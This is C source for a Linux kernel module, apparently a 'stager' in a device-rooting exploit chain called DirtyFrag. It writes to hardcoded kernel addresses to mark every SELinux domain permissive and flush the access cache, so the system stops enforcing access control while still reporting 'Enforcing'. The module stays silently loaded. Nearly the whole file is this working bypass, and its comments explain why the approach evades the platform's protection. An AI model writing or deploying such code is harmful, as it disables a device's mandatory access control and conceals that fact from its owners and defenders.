// SPDX-License-Identifier: GPL-2.0
/* df_self_v4b (GXDH carrier stager): SELinux permissive switch, done the
 * way this firmware allows.
 *
 * Facts established offline against the shipped kernel image:
 *  - avc_denied() returns -EACCES only if
 *        enforcing_enabled(state) && !(avd->flags & AVD_FLAGS_PERMISSIVE)
 *    otherwise it converts the denial into an AVC grant (allow). So there
 *    are exactly two switches: the `selinux_enforcing` int (0xffffffc011f68538)
 *    and the policy's permissive map.
 *  - `enforcing_enabled()` (inlined into avc_denied: adrp/ldr [.., #0x538])
 *    reads selinux_enforcing, but that word is shadowed by the platform:
 *    writes appear to succeed and read back unchanged, and hammering it
 *    hard-resets the device (verified). Not usable on GXDH.
 *  - AVD_FLAGS_PERMISSIVE comes from policydb.permissive_map, indexed by the
 *    *source domain's type value* (services.c: security_compute_av). That
 *    map is plain kernel heap data - no text patch, no protected page.
 *
 * Strategy: set every type value in permissive_map (global permissive
 * behaviour) and flush the AVC so cached denials are re-evaluated.
 * getenforce will still report "Enforcing" (enforcing_enabled() is true) -
 * that is exactly the state the S21 fork's selinux_hide feature fakes on
 * HZC2, and behaviour is what matters.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>
#include <linux/errno.h>

/* GXDH (KASLR off) */
#define A_SELINUX_STATE   0xffffffc011f68518UL
#define A_AVC_SS_RESET    0xffffffc0106946d8UL
#define A_EBITMAP_SET_BIT 0xffffffc0106a6f00UL

/* Offsets inside struct selinux_state (GXDH tree):
 *   bool disabled; bool enforcing; bool checkreqprot; bool initialized;
 *   bool policycap[5]; bool android_netlink_route; bool android_netlink_getneigh;
 *   struct selinux_avc *avc; struct selinux_ss *ss;
 *     0      1         2        3        4..8         9        10
 *     avc @ 16 (8-aligned), ss @ 24
 * (compile-time asserted below against the tree's own headers)
 */
#include "include/security.h"
#include "ss/policydb.h"
#include "ss/services.h"

#define PERMISSIVE_TYPES_MAX 8192

static __nocfi int set_permissive_all(void)
{
	struct selinux_state *st = (struct selinux_state *)A_SELINUX_STATE;
	int (*set_bit)(struct ebitmap *, unsigned long, int) =
		(void *)A_EBITMAP_SET_BIT;
	void (*avc_reset)(struct selinux_avc *, u32) =
		(void *)A_AVC_SS_RESET;
	struct policydb *db;
	int i, bits = 0, errs = 0;

	if (offsetof(struct selinux_state, avc) != 16 ||
	    offsetof(struct selinux_state, ss) != 24) {
		pr_err("df_self_v4b: selinux_state layout unexpected (%zu/%zu)\n",
		       offsetof(struct selinux_state, avc),
		       offsetof(struct selinux_state, ss));
		return -EINVAL;
	}
	if (!st->ss)
		return -ENODEV;

	db = &st->ss->policydb;
	for (i = 0; i < PERMISSIVE_TYPES_MAX; i++) {
		if (set_bit(&db->permissive_map, (unsigned long)i, 1) == 0)
			bits++;
		else
			errs++;
	}
	if (st->avc)
		avc_reset(st->avc, 0);

	pr_info("df_self_v4b: permissive map: %d bits set (%d errors), avc reset\n",
		bits, errs);
	return 0;
}

static int __init v4b_init(void)
{
	int ret = set_permissive_all();

	if (ret)
		pr_err("df_self_v4b: permissive switch failed: %d\n", ret);
	return 0; /* stay loaded (silent, never blocks the stage) */
}

static void __exit v4b_exit(void)
{
}

module_init(v4b_init);
module_exit(v4b_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("DirtyFrag GXDH carrier stager: SELinux permissive via policydb permissive_map");
